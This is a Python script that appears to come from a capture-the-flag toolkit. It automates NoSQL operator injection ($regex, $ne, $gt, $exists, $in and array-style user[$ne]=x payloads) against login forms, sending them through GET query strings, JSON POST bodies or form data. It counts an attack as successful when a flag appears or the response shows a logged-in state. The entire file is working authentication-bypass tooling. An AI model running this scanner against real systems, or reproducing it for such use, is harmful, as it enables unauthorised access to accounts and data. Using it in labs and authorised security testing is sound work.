#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""nosql_scan.py —— NoSQL 操作符注入扫描（MongoDB / JSON 登录框 / 查询串数组）。

支持两种投递：
  GET 查询串：user={"$regex":".*"} / user={"$ne":null} / user={"$gt":""} / user[$ne]=x
  POST JSON：{"user":{"$regex":".*"},"pass":"x"}（--json-body 或自动构造）
命中判据：响应中出现 flag；或从“未登录”变成 login=true / welcome / 登录成功等成功态。
"""
import json
import os
import sys
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from wc import *  # noqa: F401,F403

SUCCESS_RX = re.compile(
    r'("login"\s*:\s*true|"success"\s*:\s*true|\bwelcome\b|login\s+success|'
    r'登录成功|authenticated|role\s*=\s*admin|admin\s*page)',
    re.I,
)

QUERY_PAYLOADS = [
    ("$regex 全匹配", '{"$regex":".*"}'),
    ("$ne 非空", '{"$ne":null}'),
    ("$gt 空串", '{"$gt":""}'),
    ("$exists 存在", '{"$exists":true}'),
    ("数组 $ne", "[$ne]=x"),
]
JSON_PAYLOADS = [
    ("$regex 全匹配", {"$regex": ".*"}),
    ("$ne 非空", {"$ne": None}),
    ("$gt 空串", {"$gt": ""}),
    ("$exists 存在", {"$exists": True}),
    ("$in 全量", {"$in": [None, "", "admin"]}),
]


def _snippet(text, width=90):
    t = (text or "").replace("\n", " ").strip()
    return t[:width]


def _hit(base_text, base_headers, text, headers):
    """只认“相对基线新增”的 flag 或登录成功态，避免把页面原本就藏着的 flag 误判为注入命中。"""
    base_flags = set(find_flags(base_text) + find_flags_in_headers(base_headers))
    flags = [f for f in (find_flags(text) + find_flags_in_headers(headers)) if f not in base_flags]
    if flags:
        return True, flags[0]
    if SUCCESS_RX.search(text or "") and not SUCCESS_RX.search(base_text or ""):
        return True, ""
    return False, ""


def main():
    ap = common_parser("NoSQL 注入扫描：自动尝试 $regex/$ne/$gt 等操作符")
    ap.add_argument("--method", default="GET", choices=["GET", "POST"], help="默认 GET（POST 时走 JSON 体）")
    ap.add_argument("--data", default="", help="POST JSON 或表单数据")
    ap.add_argument("--field", default="", help="JSON 字段名（默认同 param 或 user）")
    ap.add_argument("--payload", default="", help="自定义操作符值（非空只测它）")
    a = ap.parse_args()

    hd = headers_from(a)
    rows = []

    if a.method == "GET":
        params = [p.strip() for p in a.param.split(",") if p.strip()] or [pick_param(a.url) or "user"]
        base_map = {}
        for param in params:
            status, base_text, base_hdrs, _dt = request(a.url, "GET", None, hd, a.timeout)
            if status == 0:
                print("[-] 原始请求失败", file=sys.stderr)
                continue
            base_map[param] = (base_text, base_hdrs)
            probes = [("自定义 payload", a.payload.strip())] if a.payload.strip() else QUERY_PAYLOADS
            for name, pl in probes:
                req_url = build_url(a.url, param, pl)
                st, text, hdrs, _ = request(req_url, "GET", None, hd, a.timeout)
                if st == 0:
                    continue
                hit, flag = _hit(base_text, base_hdrs, text, hdrs)
                if hit:
                    ev = ("命中 %s；%s" % (flag, _snippet(text))) if flag else _snippet(text)
                    row = {"level": "high", "cat": "nosql", "name": "NoSQL 操作符注入（%s）" % name,
                           "param": param, "payload": pl, "evidence": ev}
                    if flag:
                        row["flag"] = flag
                    rows.append(row)
                    break
    else:
        field = a.field.strip() or (a.param.split(",")[0].strip() if a.param else "") or "user"
        base_obj = None
        is_json = True
        if a.data.strip():
            try:
                base_obj = json.loads(a.data)
                if not isinstance(base_obj, dict):
                    base_obj = None
            except Exception:
                is_json = False
        if is_json:
            if base_obj is None:
                base_obj = {field: "admin", "pass": "wrong"}
            hjson = dict(hd)
            hjson.setdefault("Content-Type", "application/json")
            st0, base_text, base_hdrs, _dt = request(a.url, "POST", json.dumps(base_obj), hjson, a.timeout)
            if st0 != 0:
                probes = [("自定义 payload", a.payload.strip())] if a.payload.strip() else None
                if probes:
                    try:
                        val = json.loads(probes[0][1])
                    except Exception:
                        val = probes[0][1]
                    pairs = [(probes[0][0], val)]
                else:
                    pairs = JSON_PAYLOADS
                for name, val in pairs:
                    body = json.loads(json.dumps(base_obj))
                    body[field] = val
                    st, text, hdrs, _ = request(a.url, "POST", json.dumps(body), hjson, a.timeout)
                    if st == 0:
                        continue
                    hit, flag = _hit(base_text, base_hdrs, text, hdrs)
                    if hit:
                        payload_s = json.dumps({field: val}, ensure_ascii=False)
                        ev = ("命中 %s；%s" % (flag, _snippet(text))) if flag else _snippet(text)
                        row = {"level": "high", "cat": "nosql", "name": "NoSQL 操作符注入（JSON %s）" % name,
                               "param": field, "payload": payload_s, "evidence": ev}
                        if flag:
                            row["flag"] = flag
                        rows.append(row)
                        break
        else:
            # 表单兜底：user[$ne]=x 形式（部分老 PHP/Express 会解析成数组）
            pairs = urllib.parse.parse_qsl(a.data, keep_blank_values=True)
            hform = dict(hd)
            hform.setdefault("Content-Type", "application/x-www-form-urlencoded")
            st0, base_text, base_hdrs, _dt = request(a.url, "POST", a.data, hform, a.timeout)
            if st0 != 0:
                for name, pl in [("数组 $ne", "[$ne]=x"), ("$regex 全匹配", '{"$regex":".*"}')]:
                    out, hit = [], False
                    for k, v in pairs:
                        if k == field:
                            out.append((field + "[$ne]", "x") if "ne" in pl else (k, pl))
                            hit = True
                        else:
                            out.append((k, v))
                    if not hit:
                        out.append((field + "[$ne]", "x"))
                    st, text, hdrs, _ = request(a.url, "POST", urllib.parse.urlencode(out), hform, a.timeout)
                    if st == 0:
                        continue
                    ok, flag = _hit(base_text, base_hdrs, text, hdrs)
                    if ok:
                        ev = ("命中 %s；%s" % (flag, _snippet(text))) if flag else _snippet(text)
                        row = {"level": "high", "cat": "nosql", "name": "NoSQL 操作符注入（表单 %s）" % name,
                               "param": field, "payload": pl, "evidence": ev}
                        if flag:
                            row["flag"] = flag
                        rows.append(row)
                        break

    write_scan(a, rows)
    return 0


if __name__ == "__main__":
    sys.exit(main())
